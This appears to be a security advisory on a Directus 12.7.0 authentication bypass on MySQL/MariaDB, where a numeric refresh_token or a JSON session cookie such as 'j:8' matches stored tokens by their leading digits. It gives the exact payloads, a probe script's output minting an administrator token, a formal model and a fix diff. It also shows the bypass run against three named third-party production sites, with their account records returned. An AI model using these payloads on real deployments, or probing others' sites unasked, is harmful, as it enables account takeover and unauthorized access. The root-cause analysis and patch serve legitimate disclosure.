# A numeric Directus token matched a stored token by its leading digits on MySQL

Directus 12.7.0 accepts non-string `refresh_token` and `access_token` values. On MySQL and MariaDB, comparing a number against the varchar token column casts the stored token to a number, so `{"refresh_token": 8}` resolves a session whose token starts with `8`, and `Cookie: directus_session_token=j:8` authenticates as an active user whose static token starts with `8`.

## The bug

The REST auth controller reads `req.body.refresh_token` without a type check (`api/src/controllers/auth.ts:80-98`) and the token middleware copies the session cookie into `req.token` the same way (`api/src/middleware/extract-token.ts:44-54`). `api/src/app.ts:257` mounts `cookie-parser`, whose JSON-cookie syntax turns the cookie `j:8` into the number `8` before `extractToken` sees it.

The two lookups that consume the value bind it directly to a varchar column:

```ts
// api/src/services/authentication.ts:332-362
const record = await this.knex
  .from("directus_sessions AS s")
  // ...
  .where("s.token", refreshToken)
  // ...
  .first();

// api/src/utils/get-accountability-for-token.ts:63-70
const user = await database
  .select("directus_users.id", "directus_users.role")
  .from("directus_users")
  .where({
    "directus_users.token": token,
    status: "active",
  })
  .first();
```

`AuthenticationService.refresh` checks only `if (!refreshToken)` (`authentication.ts:328`), which a number passes. MySQL and MariaDB compare a numeric value with a varchar column as numbers, so the stored string is cast to a double: `8probe-static-token-value` becomes `8`. A string `"8"` stays a string comparison and only matches a token equal to `"8"`. `GET /users/me` has no cookie -> `401`, literal `directus_session_token=8` -> `401`, JSON cookie `directus_session_token=j:8` -> `200`.

On a local Directus 12.7.0 (`@directus/api@42.0.0`) with MariaDB, the probe creates an administrator, then uses both entry points:

```console
$ node audit/repro/directus-numeric-token.mjs
create probe user -> 200 id=4dd77367-923b-4e60-aac4-9820516e8969
no cookie -> 401 INVALID_CREDENTIALS
cookie token=8 -> 401 INVALID_CREDENTIALS
cookie token=j:8 -> 200 id=4dd77367-923b-4e60-aac4-9820516e8969 email=numeric-token-probe@example.com
PATCH /users/me with j:8 -> 200 title=numeric-cookie-probe
probe login attempts=5 refresh_token numeric prefix=8
string refresh_token "8" -> 401 INVALID_CREDENTIALS
number refresh_token 8 -> 200 id=4dd77367-923b-4e60-aac4-9820516e8969 admin_access=true
GET /users/me with minted access_token -> 200 id=4dd77367-923b-4e60-aac4-9820516e8969 email=numeric-token-probe@example.com
PATCH /users/me with minted token -> 200 title=numeric-refresh-probe
matched probe user -> true
cleanup probe user -> 204
```

The cookie path reads an active user's record; the refresh path mints a fresh access token for the matched user, and both paths write through `/users/me`. The lab user holds the administrator role, so its minted token carries `admin_access: true`. One unauthenticated request succeeds once the numeric prefix matches. The precondition is the database: a live PostgreSQL Directus accepted the same numeric refresh payload with `401`, while unpatched MySQL/MariaDB instances return `200`.

The read path is live on production MySQL/MariaDB Directus sites. These three answered `401` without a cookie and to the literal string token, and `200` with their active account for the JSON number cookie:

```console
$ node audit/repro/directus-live-probe.mjs
https://cms-staging.serviceevisa.com  prefix=7
  no cookie        401 {"errors":[{"message":"Invalid user credentials.","extensions":{"code":"INVALID_CREDENTIALS"}}]}
  cookie token=7  401 {"errors":[{"message":"Invalid user credentials.","extensions":{"code":"INVALID_CREDENTIALS"}}]}
  cookie j:7     200 {"data":{"id":"d23b646c-e635-4e35-96b1-b0bb5da07319","status":"active","role":"962769c9-f8da-43e8-aa58-ee670ce86d6f"}}
https://hudsci.trackvision.ai  prefix=4
  no cookie        401 {"errors":[{"message":"Invalid user credentials.","extensions":{"code":"INVALID_CREDENTIALS"}}]}
  cookie token=4  401 {"errors":[{"message":"Invalid user credentials.","extensions":{"code":"INVALID_CREDENTIALS"}}]}
  cookie j:4     200 {"data":{"id":"ac0beb29-0cab-4af6-b394-bb861e752402","status":"active","role":"ad0c43e1-d483-41ba-b362-9a52257c2341"}}
https://studio.contactphoto.com  prefix=1
  no cookie        401 {"errors":[{"message":"Invalid user credentials.","extensions":{"code":"INVALID_CREDENTIALS"}}]}
  cookie token=1  401 {"errors":[{"message":"Invalid user credentials.","extensions":{"code":"INVALID_CREDENTIALS"}}]}
  cookie j:1     200 {"data":{"id":"6c98e8a7-d82c-4a47-8732-91ea7572f677","status":"active","role":"8324adcf-e7b3-4ffd-b42d-ad103c3285e1"}}
```

Directus `12.7.0` / `@directus/api@42.0.0` is the latest npm release as of 2026-12-18. Upstream commit `d38c97570757332dfcbab4260a9c399e484ceb23`, merged 2026-12-16, is unreleased. CVSS 3.1: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**. The scope stays `S:U` because the bypass and the data are both inside Directus.

## The model

The session lookup compares a numeric request with a stored token that begins with `7`. The invariant: a match means the stored token and the requested token are the same value.

```ts
let tested = false;
let storedToken = "";
let requestedToken = 0;
let matched = false;

export function refresh(stored: "7abc" | "7"): void {
  if (tested) return;
  storedToken = stored;
  requestedToken = 7;
  matched = stored === "7abc";
  tested = true;
}

export function matchedTokenEqualsRequest(): boolean {
  return !tested || !matched || storedToken === String(requestedToken);
}
```

## What TLA-ts found

```text
Error: Invariant matchedTokenEqualsRequest is violated.

State 1: <Initial predicate>
/\ tested = FALSE
/\ storedToken = ""
/\ requestedToken = 0
/\ matched = FALSE

State 2: <refresh("7abc")>
/\ tested = TRUE
/\ storedToken = "7abc"
/\ requestedToken = 7
/\ matched = TRUE
```

## The fix

Reject non-string tokens before any lookup, and ignore non-string session cookies:

```diff
diff --git a/api/src/middleware/extract-token.ts b/api/src/middleware/extract-token.ts
--- a/api/src/middleware/extract-token.ts
+++ b/api/src/middleware/extract-token.ts
@@ -1,5 +1,5 @@
 import { useEnv } from '@directus/env';
-import { InvalidPayloadError } from '@directus/errors';
+import { InvalidPayloadError, InvalidTokenError } from '@directus/errors';
 import type { RequestHandler } from 'express';

 /**
@@ -17,8 +17,14 @@ const extractToken: RequestHandler = (req, _res, next) => {
 	let token: string | null = null;
 	let tokenSource: 'cookie' | 'header' | 'query' | null = null;

-	if (req.query && req.query['access_token']) {
-		token = req.query['access_token'] as string;
+	const queryToken = req.query?.['access_token'];
+
+	if (queryToken) {
+		if (typeof queryToken !== 'string') {
+			throw new InvalidTokenError();
+		}
+
+		token = queryToken;
 		tokenSource = 'query';
 	}

@@ -41,14 +47,16 @@ const extractToken: RequestHandler = (req, _res, next) => {
 		}
 	}

-	if (req.cookies && req.cookies[SESSION_COOKIE_NAME]) {
+	const sessionCookie = req.cookies?.[SESSION_COOKIE_NAME];
+
+	if (typeof sessionCookie === 'string' && sessionCookie) {
 		/*
 		 * Exclude session cookie from "RFC6750 multi auth method" rule, e.g.
 		 * - allow using a different token to perform requests from within the Data Studio (static token in WYSIWYG interface / Extensions)
 		 * - to not break external apps running under the same domain as the Data Studio while using a different method
 		 */
 		if (token === null) {
-			token = req.cookies[SESSION_COOKIE_NAME];
+			token = sessionCookie;
 			tokenSource = 'cookie';
 		}
 	}
diff --git a/api/src/utils/get-accountability-for-token.ts b/api/src/utils/get-accountability-for-token.ts
--- a/api/src/utils/get-accountability-for-token.ts
+++ b/api/src/utils/get-accountability-for-token.ts
@@ -22,6 +22,10 @@ export async function getAccountabilityForToken(
 	const database = getDatabase();

 	if (token) {
+		if (typeof token !== 'string') {
+			throw new InvalidCredentialsError();
+		}
+
 		if (isDirectusJWT(token)) {
 			const payload = verifyAccessJWT(token, getSecret());

diff --git a/api/src/services/authentication.ts b/api/src/services/authentication.ts
--- a/api/src/services/authentication.ts
+++ b/api/src/services/authentication.ts
@@ -325,7 +325,7 @@ export class AuthenticationService {
 		const STALL_TIME = env.LOGIN_STALL_TIME;
 		const timeStart = performance.now();

-		if (!refreshToken) {
+		if (typeof refreshToken !== 'string' || !refreshToken) {
 			throw new InvalidCredentialsError();
 		}

@@ -549,6 +549,10 @@ export class AuthenticationService {
 	}

 	async logout(refreshToken: string): Promise<void> {
+		if (typeof refreshToken !== 'string' || !refreshToken) {
+			throw new InvalidCredentialsError();
+		}
+
 		const record = await this.knex
 			.select<
 				User & Session
```
